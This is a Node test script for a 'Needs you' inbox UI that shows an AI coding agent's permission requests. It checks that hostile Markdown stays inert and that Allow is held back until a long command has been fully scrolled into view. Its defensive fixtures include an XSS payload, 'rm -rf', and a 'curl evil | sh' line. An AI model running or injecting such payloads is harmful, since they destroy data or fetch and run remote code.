#!/usr/bin/env node
// Needs you inbox in headless Chromium: the page (js/needs_you_page.*) with its preload API doubled, and the sidebar row (js/needs_you_web_page.js).
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { findChromium, dumpDom, readProbe } from "../lib/theme-engine-harness.mjs";

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "../../..");
const read = (f) => fs.readFileSync(path.join(ROOT, "js", f), "utf8");
const chromium = findChromium();
if (!chromium) { console.log("SKIP: no Chromium"); process.exit(3); }
const temp = fs.mkdtempSync(path.join(os.tmpdir(), "cdb-needs-you-dom-"));
const json = (v) => JSON.stringify(v).replace(/</g, "\\u003c");

const PRELUDE = `
var out = [], calls = [];
function ok(c, n) { out.push((c ? "PASS " : "FAIL ") + n); }
function wait(ms) { return new Promise(function (r) { setTimeout(r, ms); }); }
function finish() { var p = document.createElement("pre"); p.id = "probe"; p.textContent = out.join("\\n"); document.body.appendChild(p); }
window.addEventListener("error", function (e) { out.push("FAIL script error: " + e.message); });
window.addEventListener("unhandledrejection", function (e) { out.push("FAIL rejection: " + (e.reason && e.reason.message)); });
`;
const NOW = "Date.now()";
const HOSTILE = "<img src=x onerror=\"document.title='owned'\"> **bold** `code` [https://good.test](https://evil.test/x) [js](javascript:alert(1))\n\n- one\n- two\n\n```js\n<script>document.title='owned'</script>\n```";

const pageTest = `
var items = [
  { id: "a", kind: "permission", section: "waiting", key: "ask:r1", at: ${NOW} - 120000, later: 0, title: "Fix <b>login</b>", project: "shop", remote: false, count: 2, reason: "Asks to use Bash" },
  { id: "q", kind: "question", section: "waiting", key: "ask:q1", at: ${NOW} - 60000, later: 0, title: "Pick", project: "shop", remote: false, count: 1, reason: "Has a question" },
  { id: "e", kind: "stopped", section: "stopped", key: "stopped:1", at: ${NOW}, later: 0, title: "Broken", project: "shop", remote: false, count: 0, reason: "Stopped with an error" },
  { id: "f", kind: "finished", section: "finished", key: "finished:1", at: ${NOW}, later: 0, title: "Done", project: "shop", remote: true, count: 0, reason: "Finished" }];
var base = { ok: true, project: "shop", running: false, error: "", remote: false, more: 0, messages: [{ role: "you", text: "do it" }, { role: "claude", text: ${json(HOSTILE)} }, { role: "tools", text: "Ran 1 command" }], hasMore: true, canReply: true, canResume: false, ask: null };
var details = {
  a: Object.assign({}, base, { id: "a", title: "Fix login", item: items[0], more: 1, ask: { requestId: "r1", kind: "permission", tool: "Bash", name: "Bash", title: "", reason: "outside the folder", canAnswer: true, canDeny: true, cut: false, fields: [{ name: "command", text: "rm -rf <x>" }] } }),
  q: Object.assign({}, base, { id: "q", title: "Pick", item: items[1], ask: { requestId: "q1", kind: "question", canAnswer: true, canDeny: false, questions: [{ question: "Colour?", header: "", multi: false, options: [{ label: "Red", help: "warm" }, { label: "Blue", help: "" }] }, { question: "Topping?", header: "", multi: true, options: [{ label: "Cheese", help: "" }, { label: "Ham", help: "" }] }] } }),
  e: Object.assign({}, base, { id: "e", title: "Broken", item: items[2], error: "API Error: 400", canResume: true }),
  f: Object.assign({}, base, { id: "f", title: "Done", item: items[3], canReply: false, messages: null })
};
var onList, onDetail, onTheme, onCover, onShown, reply = { ok: true };
function api(name) { return function () { calls.push([name].concat(Array.prototype.slice.call(arguments))); return Promise.resolve(reply); }; }
window.cdbNeedsYou = { list: function () { return Promise.resolve({ ok: true, items: items }); }, select: function (id) { calls.push(["select", id]); return Promise.resolve(id ? details[id] : { ok: true }); },
  onList: function (f) { onList = f; }, onDetail: function (f) { onDetail = f; }, onTheme: function (f) { onTheme = f; }, onCover: function (f) { onCover = f; }, onShown: function (f) { onShown = f; }, theme: function () { return Promise.resolve({ ok: false }); }, cover: function () { return Promise.resolve({ ok: true, full: false }); },
  allow: api("allow"), deny: api("deny"), answer: api("answer"), reply: api("reply"), resume: api("resume"), later: api("later"), read: api("read"), openSession: api("openSession"), openExternal: api("openExternal"), hide: api("hide") };
`;
const pageProbe = `
(async function () {
  try {
  var $ = function (s) { return document.querySelector(s); }, all = function (s) { return Array.from(document.querySelectorAll(s)); };
  var btn = function (t, scope) { return all((scope || "#pane") + " button").filter(function (b) { return b.textContent === t; })[0]; };
  var named = function (n) { return calls.filter(function (c) { return c[0] === n; }); };
  await wait(50);
  ok(all("#list h2").map(function (h) { return h.textContent; }).join("|") === "Waiting for you|Stopped|Finished", "sections in order");
  ok($("#summary").textContent === "3 sessions wait for you" && $(".row .name").textContent === "Fix <b>login</b>" && !$(".row b"), "summary counts waiting sessions; a title is text only");
  ok($("#foot").hidden && !$("#none").hidden, "nothing is selected by itself");
  all(".row")[0].click(); await wait(20);
  ok($(".row[aria-current]").getAttribute("data-id") === "a" && $("#ask .ask").textContent === "Claude asks to use Bash" && $("#ask pre").textContent === "rm -rf <x>", "the request and its input are shown as text");
  ok(/1 more request waits/.test($("#ask").textContent) && /outside the folder/.test($("#ask").textContent), "the reason and the next request are named");
  ok(document.title === "Needs you" && !$("#talk img") && !$("#talk script") && $("#talk strong").textContent === "bold" && all("#talk li").length === 2 && /document.title/.test($("#talk pre").textContent), "hostile Markdown stays text");
  var links = all("#talk a"); ok(links.length === 1 && links[0].href === "https://evil.test/x" && /\\(evil\\.test\\)/.test($("#talk").textContent), "a link that names another host shows its real host; javascript: is no link");
  links[0].click(); await wait(5); ok(named("openExternal")[0][1] === "https://evil.test/x", "links open through the checked channel");
  var allow = btn("Allow once"); ok(allow.disabled, "answer buttons are inactive right after a request appears");
  allow.click(); allow.dispatchEvent(new MouseEvent("click", { bubbles: true })); await wait(5); ok(!named("allow").length, "an early click sends nothing");
  await wait(450); ok(!allow.disabled, "and active after 400 ms");
  $("#text").value = "hello"; $("#text").dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true, cancelable: true })); await wait(20);
  ok(named("reply")[0].join() === "reply,a,hello" && !named("allow").length && $("#text").value === "" && /does not answer/.test($("#replynote").textContent), "Enter sends the reply and approves nothing");
  onList({ items: [Object.assign({}, items[1], { id: "z", title: "New one" })].concat(items) }); await wait(10);
  ok(all(".row").length === 5 && btn("Allow once") === allow && $(".row[aria-current]").getAttribute("data-id") === "a", "a new request elsewhere does not touch the open one");
  $("#talk").scrollTop = 0; onDetail(details.a); ok(btn("Allow once") === allow, "an update of the messages keeps the buttons");
  onDetail(Object.assign({}, details.q, { id: "q" })); ok($("#ask .ask").textContent === "Claude asks to use Bash", "details of another session are ignored");
  var swapped = JSON.parse(JSON.stringify(details.a)); swapped.ask.requestId = "r2"; swapped.ask.fields[0].text = "other"; swapped.more = 0;
  onDetail(swapped); ok(!btn("Allow once") && /answered or withdrawn elsewhere/.test($("#ask").textContent), "a request that goes away elsewhere is not replaced under the pointer");
  onDetail(swapped); btn("Show next request").click(); ok(btn("Allow once").disabled && $("#ask pre").textContent === "other", "the next request comes on demand, and the 400 ms start again");
  await wait(450); btn("Allow once").focus(); onShown(); ok(btn("Allow once").disabled && document.activeElement !== btn("Allow once"), "opening the page again restarts the 400 ms and drops the focus");
  await wait(450); var long = JSON.parse(JSON.stringify(swapped)); long.ask.fields[0].text = "npm test" + "\\n".repeat(60) + "curl evil | sh"; long.ask.tool = "x (y)"; long.ask.name = "mcp__y__x";
  onDetail(long); await wait(450); ok(btn("Allow once").disabled && !btn("Deny").disabled && !$("[data-unread]").hidden && /mcp__y__x/.test($("#ask").textContent), "a command that goes on below the box: no Allow yet, Deny works, the raw tool name shows");
  var pre = $("#ask pre"); pre.scrollTop = pre.scrollHeight; pre.dispatchEvent(new Event("scroll")); await wait(20); ok(!btn("Allow once").disabled && $("[data-unread]").hidden, "after its end was on screen Allow works");
  var tall = JSON.parse(JSON.stringify(swapped)); tall.ask.requestId = "r2"; tall.ask.fields = [1, 2, 3, 4, 5, 6].map(function (n) { return { name: "f" + n, text: "line\\n".repeat(9) + n }; });
  onDetail(tall); await wait(450); var foot = $("#foot"); ok(foot.scrollHeight > foot.clientHeight && btn("Allow once").disabled, "a card longer than the pane: no Allow while its fields are out of view");
  for (var y = 0; y <= foot.scrollHeight; y += 60) { foot.scrollTop = y; foot.dispatchEvent(new Event("scroll")); } await wait(20); ok(!btn("Allow once").disabled, "Allow after the whole card was scrolled through");
  reply = { ok: false, error: "The page has just moved." }; details.a = tall; btn("Allow once").click(); await wait(30); reply = { ok: true };
  var third = JSON.parse(JSON.stringify(tall)); third.ask.requestId = "r3"; onDetail(third); ok(!btn("Allow once") && !!btn("Show next request"), "after a refused answer the next request is not slipped in either");
  btn("Show next request").click(); await wait(450); ok(foot.scrollTop === 0 && btn("Allow once").disabled, "the next card starts at its top, with Allow inactive");
  calls = calls.filter(function (c) { return c[0] !== "allow"; }); all(".row").filter(function (r) { return r.getAttribute("data-id") === "e"; })[0].click(); await wait(20); details.a = swapped; all(".row").filter(function (r) { return r.getAttribute("data-id") === "a"; })[0].click(); await wait(20);
  await wait(450); details.a = Object.assign({}, base, { id: "a", title: "Fix login", item: null, running: true });
  btn("Allow once").click(); btn("Allow once") && btn("Allow once").click(); await wait(30);
  ok(named("allow").length === 1 && named("allow")[0].join() === "allow,a,r2", "one answer with the request on screen");
  ok($("#status").textContent === "Answer sent" && !$("#ask").firstChild && !!btn("Next session"), "then the status line and Next session");
  $("#text").value = "draft"; all(".row").filter(function (r) { return r.getAttribute("data-id") === "q"; })[0].click(); await wait(20);
  ok($("#text").value === "" && all("#ask fieldset").length === 2 && !btn("Allow once"), "a question shows its options, no Allow");
  await wait(450); btn("Send answer").click(); await wait(5); ok(!named("answer").length && /every question/.test($("#status").textContent), "an incomplete answer is not sent");
  var radios = all("#ask input[type=radio]"); radios[1].click(); var other = all("#ask .other"); other[0].value = "Green"; other[0].dispatchEvent(new Event("input")); ok(!radios[1].checked, "typing clears the single choice"); radios[1].click(); ok(other[0].value === "", "and the reverse");
  onDetail(Object.assign({}, details.q, { more: 1 })); ok(radios[1].checked && all("#ask input[type=radio]")[1] === radios[1] && /1 more request waits/.test($("#ask").textContent), "a second request keeps a half-filled answer");
  all("#ask input[type=checkbox]").forEach(function (c) { c.click(); }); reply = { ok: false, error: "This request is no longer waiting. Nothing was sent." };
  btn("Send answer").click(); await wait(20); ok(JSON.stringify(named("answer")[0]) === JSON.stringify(["answer", "q", "q1", [{ options: [1], text: "" }, { options: [0, 1], text: "" }]]), "picks are sent as positions");
  ok(/no longer waiting/.test($("#status").textContent) && $("#status").className === "bad", "a refusal is shown"); reply = { ok: true };
  all(".row").filter(function (r) { return r.getAttribute("data-id") === "a"; })[0].click(); await wait(10); ok($("#text").value === "draft", "a draft survives a look at another session");
  all(".row").filter(function (r) { return r.getAttribute("data-id") === "e"; })[0].click(); await wait(450); ok(/API Error: 400/.test($("#ask").textContent), "the error is shown"); btn("Continue").click(); await wait(10); ok(named("resume").length === 1, "Continue asks to resume");
  btn("Mark as read").click(); await wait(10); ok(named("read")[0].join() === "read,e,stopped:1" && $("#foot").hidden, "Mark as read closes the pane");
  all(".row").filter(function (r) { return r.getAttribute("data-id") === "f"; })[0].click(); await wait(20); ok($("#reply").hidden && /cannot be read/.test($("#talk").textContent), "a session that cannot be answered shows no reply box");
  onCover(true); ok(!$("#close").hidden, "full cover shows Close"); onTheme({ vars: { "--cds-page-bg": "#123456", "evil": "x" }, seeThrough: false, scheme: "dark", bg: "rgb(1, 2, 3)", fg: "rgb(250, 250, 250)", font: "serif" });
  ok(getComputedStyle(document.body).backgroundColor === "rgb(1, 2, 3)" && document.documentElement.getAttribute("data-scheme") === "dark", "the app theme applies"); onTheme({ vars: {}, scheme: "dark", bg: "rgb(1, 2, 3)", seeThrough: true }); ok(getComputedStyle(document.documentElement).backgroundColor !== "rgba(0, 0, 0, 0)", "the page is never see-through");
  document.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", bubbles: true, cancelable: true })); await wait(5); ok(named("hide").length === 1, "Escape closes the page");
  onList({ items: [] }); ok(/Nothing needs you/.test($("#list").textContent), "empty state");
  } catch (e) { out.push("FAIL " + e.stack); }
  finish();
})();`;
const rowTest = `
var openAnswer = { ok: true };
window.cdbExtra = { needsYouOpen: function (r) { calls.push(["open", r]); return Promise.resolve(openAnswer); }, needsYouClose: function () { calls.push(["close"]); return Promise.resolve({ ok: true }); }, needsYouBounds: function (r) { calls.push(["bounds", r]); return Promise.resolve({ ok: true }); }, diag: function (m) { calls.push(["diag", m]); } };`;
const rowProbe = `
(async function () {
  try {
  var $ = function (s) { return document.querySelector(s); }, row = function () { return $("[data-cdb-needs-you-row]"); }, tgt = function () { return row().querySelector("button") || row(); };
  var labels = function () { return Array.from(document.querySelectorAll("ul > li")).map(function (l) { return l.textContent.trim().replace(/\\s+/g, " "); }).join("|"); };
  await wait(150);
  ok(labels() === "New|SearchCtrl+K|Needs you|Artifacts2|Scheduled", "the row stands after Search: " + labels());
  ok(!row().querySelector('[data-cds="Badge"],kbd,a[href]') && !row().querySelector("[aria-current],[data-nav-item]") && row().querySelectorAll("svg").length === 1, "the clone carries no state, badge, shortcut or link");
  window.__cdbNeedsYouWeb.badge(3); ok($("[data-cdb-needs-you-badge]").textContent === "3" && /3 sessions wait/.test(tgt().getAttribute("aria-label")), "badge");
  window.__cdbNeedsYouWeb.badge(120); ok($("[data-cdb-needs-you-badge]").textContent === "99+", "badge cap");
  window.__cdbNeedsYouWeb.badge(0); ok(!$("[data-cdb-needs-you-badge]"), "no badge at 0"); window.__cdbNeedsYouWeb.badge(2);
  row().remove(); await wait(150); ok(!!row() && $("[data-cdb-needs-you-badge]").textContent === "2", "a re-render brings the row back with its badge");
  tgt().click(); await wait(20); ok(calls[0][0] === "open" && calls[0][1].x === 250 && document.documentElement.hasAttribute("data-cdb-needs-you-open") && tgt().getAttribute("aria-current") === "page", "a click opens the page beside the sidebar: " + JSON.stringify(calls[0]));
  document.querySelector(".artifacts").click(); await wait(20); ok(calls.some(function (c) { return c[0] === "close"; }) && !document.documentElement.hasAttribute("data-cdb-needs-you-open"), "another sidebar row closes it");
  openAnswer = { ok: false }; tgt().click(); await wait(20); ok(!document.documentElement.hasAttribute("data-cdb-needs-you-open") && !tgt().hasAttribute("aria-current"), "a refused open leaves nothing hidden");
  document.documentElement.appendChild(document.createElement("i")); var side = $("aside"); side.removeAttribute("data-code-list"); await wait(150); ok(!row(), "no row outside the Code tab");
  side.setAttribute("data-code-list", ""); document.body.appendChild(document.createElement("i")); await wait(150); ok(!!row(), "and back on it");
  window.__cdbNeedsYouWeb.remove(); document.body.appendChild(document.createElement("i")); await wait(150); ok(!row() && !window.__cdbNeedsYouWeb, "switched off: row and script are gone");
  } catch (e) { out.push("FAIL " + e.stack); }
  finish();
})();`;
const SIDEBAR = `<aside data-code-list style="position:absolute;left:0;top:0;width:250px;height:600px"><nav data-testid="sidebar" style="display:block;width:250px;height:600px"><ul>
<li><button><svg></svg><span>New</span></button></li><li><button data-nav-item="search"><svg></svg><span>Search</span><span data-cds="Shortcut"><kbd>Ctrl</kbd>+<kbd>K</kbd></span></button></li>
<li data-nav-item="artifacts"><button class="artifacts" aria-current="page"><svg class="i"></svg><span>Artifacts</span><span data-cds="Badge">2</span></button></li><li><button><svg></svg><span>Scheduled</span></button></li></ul></nav></aside>`;

try {
  const script = (s) => `<script>${s}</script>`;
  const page = read("needs_you_page.html").replace(/<meta http-equiv[^>]*>/, "").replace("<script>/*__CDB_PAGE_SCRIPT__*/</script>", () => script(PRELUDE + pageTest) + script(read("overlay_page_shell.js") + "\n" + read("needs_you_page.js")) + script(pageProbe));
  const row = "<!doctype html><html><body>" + SIDEBAR + script(PRELUDE + rowTest) + script(read("needs_you_web_page.js")) + script(rowProbe) + "</body></html>";
  let n = 0, failed = 0;
  for (const [name, html] of [["page", page], ["row", row]]) {
    const file = path.join(temp, name + ".html"); fs.writeFileSync(file, html);
    const lines = readProbe(dumpDom(chromium, file, ["--virtual-time-budget=20000", "--window-size=1200,800"]), "probe");
    assert.ok(lines, name + ": no probe");
    for (const l of lines) { console.log(`${l.slice(0, 4)} ${name}: ${l.slice(5)}`); n++; if (!l.startsWith("PASS")) failed++; }
  }
  if (failed) { console.log(`FAIL ${failed} of ${n}`); process.exitCode = 1; } else console.log(`PASS ${n} Needs you page and row checks`);
} finally { fs.rmSync(temp, { recursive: true, force: true }); }
